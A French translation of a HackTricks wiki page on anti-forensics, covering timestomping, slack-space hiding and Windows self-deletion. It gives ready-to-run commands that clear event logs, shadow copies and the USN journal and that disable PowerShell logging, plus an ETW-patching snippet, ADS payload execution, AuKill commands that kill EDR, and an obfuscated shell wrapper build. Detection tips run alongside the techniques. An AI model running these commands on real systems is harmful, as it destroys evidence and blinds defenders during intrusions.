# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Techniques anti-forensiques

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Horodatages

Un attaquant peut vouloir **modifier les horodatages des fichiers** pour éviter d'être détecté.\
Il est possible de trouver les horodatages dans la MFT, dans les attributs `$STANDARD_INFORMATION` \_\_ et \_\_ `$FILE_NAME`.

Les deux attributs possèdent 4 horodatages : **modification**, **accès**, **création** et **modification de l'entrée MFT** (MACE ou MACB).

**L'Explorateur Windows** et d'autres outils affichent les informations de **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp - outil anti-forensique

Cet outil **modifie** les informations d'horodatage dans **`$STANDARD_INFORMATION`** **mais** **pas** les informations dans **`$FILE_NAME`**. Il est donc possible d'**identifier** une **activité** **suspecte**.

### Usnjrnl

Le **journal USN** (journal des numéros de séquence de mise à jour) est une fonctionnalité de NTFS (système de fichiers Windows NT) qui suit les modifications du volume. L'outil [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) permet d'examiner ces modifications.

![TimeStomp - outil anti-forensique - Usnjrnl : Le journal USN (journal des numéros de séquence de mise à jour) est une fonctionnalité de NTFS (système de fichiers Windows NT) qui suit les modifications du volume. Le...](<../../images/image (801).png>)

L'image précédente montre la **sortie** affichée par l'**outil** , dans laquelle on peut observer que des **modifications ont été apportées** au fichier.

### $LogFile

**Toutes les modifications des métadonnées d'un système de fichiers sont consignées** dans un processus appelé [journalisation anticipée](https://en.wikipedia.org/wiki/Write-ahead_logging). Les métadonnées consignées sont conservées dans un fichier nommé `**$LogFile**`, situé dans le répertoire racine d'un système de fichiers NTFS. Des outils tels que [LogFileParser](https://github.com/jschicht/LogFileParser) peuvent servir à analyser ce fichier et à identifier les modifications.

![Usnjrnl - $LogFile : Toutes les modifications des métadonnées d'un système de fichiers sont consignées dans un processus appelé journalisation anticipée. Les métadonnées consignées sont conservées dans un fichier nommé $LogFile , situé dans le répertoire racine...](<../../images/image (137).png>)

Là encore, la sortie de l'outil permet de voir que **des modifications ont été apportées**.

Avec le même outil, il est possible d'identifier **à quelle heure les horodatages ont été modifiés** :

![Usnjrnl - $LogFile : Avec le même outil, il est possible d'identifier à quelle heure les horodatages ont été modifiés](<../../images/image (1089).png>)

- CTIME : heure de création du fichier
- ATIME : heure de modification du fichier
- MTIME : modification de l’enregistrement MFT du fichier
- RTIME : heure d’accès au fichier

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>Comparaison de `$STANDARD_INFORMATION` et `$FILE_NAME`

Une autre façon de repérer les fichiers modifiés suspects consiste à comparer les heures des deux attributs afin de détecter les **écarts**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosecondes

Les horodatages **NTFS** ont une **précision** de **100 nanosecondes**. Par conséquent, trouver des fichiers dont les horodatages sont du type 2010-10-10 10:10:**00.000:0000 est très suspect**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - Outil anti-forensique

Cet outil peut modifier les deux attributs `$STARNDAR_INFORMATION` et `$FILE_NAME`. Cependant, depuis Windows Vista, un système d’exploitation en cours d’exécution est nécessaire pour modifier ces informations.

## <span class="translation-source-anchor" id="data-hiding"></span>Dissimulation de données

NFTS utilise des clusters et une taille minimale d’information. Cela signifie que si un fichier occupe un cluster et demi, **la moitié restante ne sera jamais utilisée** tant que le fichier n’est pas supprimé. Il est alors possible de **cacher des données dans cet espace résiduel**.

Il existe des outils comme slacker qui permettent de dissimuler des données dans cet espace « caché ». Cependant, une analyse de `$logfile` et de `$usnjrnl` peut révéler que des données ont été ajoutées :

![SetMace - Outil anti-forensique - Dissimulation de données : Il existe des outils comme slacker qui permettent de dissimuler des données dans cet espace « caché ». Cependant, une analyse de $logfile et de $usnjrnl peut révéler que...](<../../images/image (1060).png>)

Il est alors possible de récupérer l’espace résiduel à l’aide d’outils comme FTK Imager. Notez que ce type d’outil peut enregistrer le contenu sous une forme obscurcie, voire chiffrée.

## UsbKill

Cet outil **éteint l’ordinateur si un changement est détecté sur les ports USB** .\
Pour le découvrir, on peut examiner les processus en cours et **vérifier chaque script Python en cours d’exécution**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Distributions Linux live

Ces distributions sont **exécutées dans la mémoire vive** . Le seul moyen de les détecter est **de vérifier si le système de fichiers NTFS est monté avec des autorisations d’écriture**. S’il est monté en lecture seule, il sera impossible de détecter l’intrusion.

## <span class="translation-source-anchor" id="secure-deletion"></span>Suppression sécurisée

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Auto-suppression différée sous Windows

Une image Windows en cours d’exécution peut être verrouillée tant que son processus est actif. Un processus peut confier la suppression à un processus enfant `cmd.exe`, utiliser `choice` comme temporisateur, puis se terminer avant que l’interpréteur de commandes n’exécute `del`. Le délai permet au processus d’origine de libérer son handle d’image ; il faut mettre le chemin complet entre guillemets s’il contient des espaces.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Lorsque cette chaîne est fournie directement comme argument à `cmd.exe`, plutôt que saisie depuis une autre invite interactive `cmd`, utilisez `&` au lieu de `^&` et `>nul` au lieu de `^>nul`. Cela supprime l’entrée de répertoire ; il ne s’agit **pas d’un effacement sécurisé** et cela n’efface pas les traces d’exécution, de tâches, de journal du système de fichiers ni les autres traces forensiques. Recherchez les processus enfants `cmd.exe` de courte durée dont la ligne de commande combine `choice /T`, `Del` et le chemin de l’image du processus parent.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Configuration de Windows

Il est possible de désactiver plusieurs méthodes de journalisation de Windows afin de compliquer considérablement l’enquête forensique.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Désactiver les horodatages : UserAssist

Il s’agit d’une clé de Registre qui conserve les dates et les heures auxquelles chaque exécutable a été lancé par l’utilisateur.

La désactivation de UserAssist nécessite deux étapes :

1. Définissez les deux clés de Registre `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` et `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled` sur zéro afin d’indiquer que nous souhaitons désactiver UserAssist.
2. Effacez les sous-arborescences du Registre qui ressemblent à `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Désactiver les horodatages : Prefetch

Cette fonctionnalité enregistre des informations sur les applications exécutées afin d’améliorer les performances du système Windows. Toutefois, ces informations peuvent également être utiles en criminalistique numérique.

- Lancez `regedit`
- Sélectionnez le chemin d’accès au fichier `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Faites un clic droit sur `EnablePrefetcher` et `EnableSuperfetch`
- Sélectionnez Modifier pour chacune de ces entrées afin de remplacer la valeur 1 (ou 3) par 0
- Redémarrez

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Désactiver les horodatages : heure du dernier accès

Chaque fois qu’un dossier est ouvert sur un volume NTFS d’un serveur Windows NT, le système **met à jour un champ d’horodatage pour chaque dossier répertorié**, appelé heure du dernier accès. Sur un volume NTFS très sollicité, cela peut affecter les performances.

1. Ouvrez l’Éditeur du Registre (Regedit.exe).
2. Accédez à `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Recherchez `NtfsDisableLastAccessUpdate`. Si cette entrée n’existe pas, ajoutez cette valeur DWORD et définissez-la sur 1 pour désactiver le processus.
4. Fermez l’Éditeur du Registre et redémarrez le serveur.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Supprimer l’historique USB

Toutes les **entrées de périphériques USB** sont stockées dans le Registre Windows, sous la clé **USBSTOR** , qui contient des sous-clés créées chaque fois que vous connectez un périphérique USB à votre PC ou ordinateur portable. Vous trouverez cette clé ici : H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **En la supprimant** , vous effacerez l’historique USB.\
Vous pouvez également utiliser l’outil [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) pour vous assurer de les avoir supprimés (et les supprimer).

Un autre fichier qui enregistre des informations sur les périphériques USB est `setupapi.dev.log`, situé dans `C:\Windows\INF`. Il devrait également être supprimé.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Désactiver les clichés instantanés

**Répertoriez** les clichés instantanés avec `vssadmin list shadowstorage`\
**Supprimez** -les en exécutant `vssadmin delete shadow`

Vous pouvez également les supprimer via l’interface graphique en suivant les étapes proposées dans [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Pour désactiver les clichés instantanés, suivez les [étapes indiquées ici](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows) :

1. Ouvrez le programme Services en saisissant « services » dans le champ de recherche textuelle après avoir cliqué sur le bouton Démarrer de Windows.
2. Dans la liste, recherchez « Cliché instantané des volumes », sélectionnez-le, puis accédez à Propriétés en faisant un clic droit.
3. Choisissez Désactivé dans le menu déroulant « Type de démarrage », puis confirmez la modification en cliquant sur Appliquer et OK.

Il est également possible de modifier dans le Registre la configuration des fichiers qui seront copiés dans le cliché instantané `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Écraser les fichiers supprimés

- Vous pouvez utiliser un **outil Windows** : `cipher /w:C` Cette commande indique à cipher d’effacer toutes les données de l’espace disque disponible et inutilisé du lecteur C.
- Vous pouvez également utiliser des outils comme [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Supprimer les journaux d’événements Windows

- Windows + R --> eventvwr.msc --> Développez « Journaux Windows » --> Cliquez avec le bouton droit sur chaque catégorie, puis sélectionnez « Effacer le journal »
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Désactiver les journaux d’événements Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Dans la section Services, désactivez le service « Journal des événements Windows »
- `WEvtUtil.exec clear-log` ou `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Désactiver $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Falsification avancée des journaux et des traces (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Journalisation des blocs de script et des modules PowerShell

Les versions récentes de Windows 10/11 et de Windows Server conservent **de nombreux artefacts forensiques PowerShell** dans
`Microsoft-Windows-PowerShell/Operational` (événements 4104/4105/4106).  
Les attaquants peuvent les désactiver ou les effacer à la volée :

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Les défenseurs doivent surveiller les modifications apportées à ces clés de Registre et les suppressions massives d’événements PowerShell.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Correctif ETW (Event Tracing for Windows)

Les produits de sécurité des terminaux s’appuient fortement sur ETW. Une méthode d’évasion populaire en 2024 consiste à
modifier `ntdll!EtwEventWrite`/`EtwEventWriteFull` en mémoire afin que chaque appel ETW renvoie `STATUS_SUCCESS`
sans émettre l’événement :<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Les PoC publics (p. ex. `EtwTiSwallow`) mettent en œuvre la même primitive en PowerShell ou en C++.  
Comme le correctif est **propre au processus**, les solutions EDR exécutées dans d’autres processus peuvent ne pas le détecter.<sup>[[5]](#references)</sup>
Détection : comparer `ntdll` en mémoire à sa version sur disque, ou intercepter les appels avant le mode utilisateur.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Résurgence des flux de données alternatifs (ADS)

Des campagnes de logiciels malveillants en 2023 (p. ex. les chargeurs de **FIN12** ) ont utilisé des ADS pour dissimuler des binaires de deuxième étape
aux scanners traditionnels :

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Énumérez les flux avec `dir /R`, `Get-Item -Stream *` ou `streams64.exe` de Sysinternals.
La copie du fichier hôte sur FAT/exFAT ou via SMB supprime le flux caché et peut permettre
aux enquêteurs de récupérer la charge utile.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD et « AuKill » (2023)

L’approche « Bring Your Own Vulnerable Driver » (apporter son propre pilote vulnérable) est désormais couramment utilisée à des fins d’**anti-investigation** lors d’intrusions par rançongiciel
.  
L’outil open source **AuKill** charge un pilote signé, mais vulnérable (`procexp152.sys`), pour
suspendre ou arrêter les solutions EDR et les outils de détection forensique **avant le chiffrement et la destruction des journaux** :<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Le pilote est ensuite supprimé, ne laissant que peu de traces.<sup>[[1]](#references)</sup>  
Mesures d’atténuation : activez la liste de blocage des pilotes vulnérables de Microsoft (HVCI/SAC)
et déclenchez une alerte en cas de création de services noyau à partir de chemins accessibles en écriture par les utilisateurs.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Anti-investigation sous Linux : auto-correction et C2 dans le cloud (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Auto-correction des services compromis pour réduire la détection (Linux)
Les adversaires « s’auto-corrigent » de plus en plus en modifiant un service juste après l’avoir exploité, à la fois pour empêcher une nouvelle exploitation et réduire les détections fondées sur les vulnérabilités. L’idée consiste à remplacer les composants vulnérables par les dernières versions légitimes des binaires/JAR en amont, afin que les scanners signalent que l’hôte est à jour, tandis que la persistance et le C2 restent en place.<sup>[[3]](#references)</sup>

Exemple : exécution de code à distance dans Apache ActiveMQ OpenWire (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Après l’exploitation, les attaquants ont récupéré des JAR légitimes depuis Maven Central (repo1.maven.org), supprimé les JAR vulnérables de l’installation d’ActiveMQ, puis redémarré le courtier.
- Cela a neutralisé la vulnérabilité RCE initiale tout en maintenant d’autres points d’accès (cron, modifications de la configuration SSH, implants C2 distincts).

Exemple opérationnel (illustratif)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Conseils d’investigation et de recherche de menaces
- Examinez les répertoires des services à la recherche de remplacements non planifiés de binaires/JAR :
  - Debian/Ubuntu : `dpkg -V activemq` et comparez les hachages/chemins des fichiers avec ceux des miroirs de dépôts.
  - RHEL/CentOS : `rpm -Va 'activemq*'`
  - Recherchez les versions de JAR présentes sur le disque qui ne sont pas gérées par le gestionnaire de paquets, ou les liens symboliques modifiés hors procédure.
- Chronologie : `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` pour corréler ctime/mtime avec la période de compromission.
- Historique du shell/télémétrie des processus : recherchez des traces de `curl`/`wget` vers `repo1.maven.org` ou d’autres CDN d’artefacts, immédiatement après l’exploitation initiale.
- Gestion des changements : vérifier qui a appliqué le « correctif » et pourquoi, et pas seulement qu’une version corrigée est présente.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 via un service cloud avec jetons Bearer et stagers anti-analyse
Les techniques observées combinent plusieurs voies C2 longue distance et un empaquetage anti-analyse :<sup>[[3]](#references)</sup>
- Chargeurs ELF PyInstaller protégés par mot de passe pour compliquer le sandboxing et l’analyse statique (par ex., PYZ chiffré, extraction temporaire dans `/_MEI*`).
  - Indicateurs : résultats de `strings` tels que `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Artefacts d’exécution : extraction vers `/tmp/_MEI*` ou vers des chemins `--runtime-tmpdir` personnalisés.
- C2 reposant sur Dropbox et utilisant des jetons OAuth Bearer codés en dur
  - Marqueurs réseau : `api.dropboxapi.com` / `content.dropboxapi.com` avec `Authorization: Bearer <token>`.
  - Rechercher dans les données proxy/NetFlow/Zeek/Suricata les connexions HTTPS sortantes vers les domaines Dropbox depuis des charges de travail serveur qui ne synchronisent normalement pas de fichiers.
- C2 parallèle/de secours via un tunnel (par ex., Cloudflare Tunnel `cloudflared`), afin de conserver le contrôle si un canal est bloqué.
  - IOC sur les hôtes : processus/unités `cloudflared`, configuration dans `~/.cloudflared/*.json`, connexions sortantes sur le port 443 vers les points de présence Cloudflare.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Persistance et « annulation du renforcement de la sécurité » pour maintenir l’accès (exemples Linux)
Les attaquants associent fréquemment l’autocorrection à des voies d’accès durables :<sup>[[3]](#references)</sup>
- Cron/Anacron : modifications de la configuration `0anacron` dans chaque répertoire `/etc/cron.*/` pour une exécution périodique.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Annulation du renforcement de la configuration SSH : activation des connexions root et modification des shells par défaut pour les comptes à faibles privilèges.
  - Rechercher l’activation des connexions root :
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Rechercher des shells interactifs suspects sur les comptes système (par ex., `games`) :
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Artefacts de balise aléatoires, aux noms courts (8 lettres alphabétiques), déposés sur le disque et qui contactent également un C2 cloud :
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Les équipes de défense devraient corréler ces artefacts avec l’exposition externe et les événements de mise à jour des services afin de découvrir les mécanismes d’autoréparation anti-forensique utilisés pour dissimuler l’exploitation initiale.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Exécution d’un shell intégré statiquement

Un script enveloppeur intégrant un interpréteur et des implémentations de commandes peut exécuter les opérations shell prises en charge au sein d’un seul exécutable, au lieu de lancer `/bin/sh` et des processus utilitaires distincts. HimitsuShell crée un tel binaire statique musl. Contrairement aux [enveloppeurs SHc](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), ses commandes intégrées n’ont pas besoin de lancer le shell hôte ni un processus utilitaire distinct. Les commandes non prises en charge peuvent être exécutées par le shell système.<sup>[[9]](#references)</sup>

Cela réduit la visibilité des processus shell et des appels `execve` des processus enfants.<sup>[[9]](#references)</sup> Le processus enveloppeur et ses appels système restent observables via les points de trace du noyau ; l’affirmation du projet selon laquelle il serait invisible, même pour le traçage du noyau, ne doit donc pas être prise au pied de la lettre.<sup>[[9]](#references)[[11]](#references)</sup>

Pour la compilation x86_64 documentée, conservez le nom `launcher.sh` pour le fichier d’entrée et copiez-le dans le conteneur avant la compilation. Le résultat est `safeLauncher` :<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

Le script public `compile.sh` chiffre le script avec AES-256-CTR, chiffre la valeur d’expiration et les clés/IV intermédiaires avec AES-256-CBC, convertit les fichiers chiffrés en tableaux C avec `xxd -i`, puis les lie à `lib.bc` avec `-static -s`. La clé de chiffrement finale et l’IV sont également intégrés ; il s’agit donc d’une protection contre l’extraction statique opportuniste, et non d’un secret impossible à récupérer.<sup>[[10]](#references)</sup>

Les passes LLVM par défaut sont `-sobf` et `-sub`. Modifiez `/var/work/compile.sh` avant la compilation pour activer les autres options documentées, comme l’aplatissement du flot de contrôle (`fla`) ou le flot de contrôle factice (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Testez la compatibilité des scripts avant de vous fier à cette enveloppe : le projet cible la syntaxe du shell POSIX, avertit que les scripts Bash/Zsh peuvent échouer et précise que les commandes qui ne font pas partie de son jeu intégré invoquent le shell système.<sup>[[9]](#references)</sup>

Pour l’analyse des flots de contrôle aplatis, consultez [contourner un flot de contrôle aplati au moyen d’une tranche d’exécution étroite](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Sophos X-Ops – AuKill : un pilote vulnérable militarisé pour désactiver les EDR (mars 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Modifier EtwEventWrite pour rester furtif : détection et chasse aux menaces (juin 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Des correctifs pour assurer la persistance : comment le logiciel malveillant Linux DripDropper circule dans le cloud](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Exécution de code à distance via OpenWire dans Apache ActiveMQ (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Masquer votre .NET – ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Découverte d’une variante de SectopRAT intégrée à un logiciel légitime](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – commande choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – commande del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [Lisez-moi de HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Script de compilation de HimitsuShell](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Histogrammes d’événements du noyau Linux et traçage des appels système](https://docs.kernel.org/trace/histogram.html)
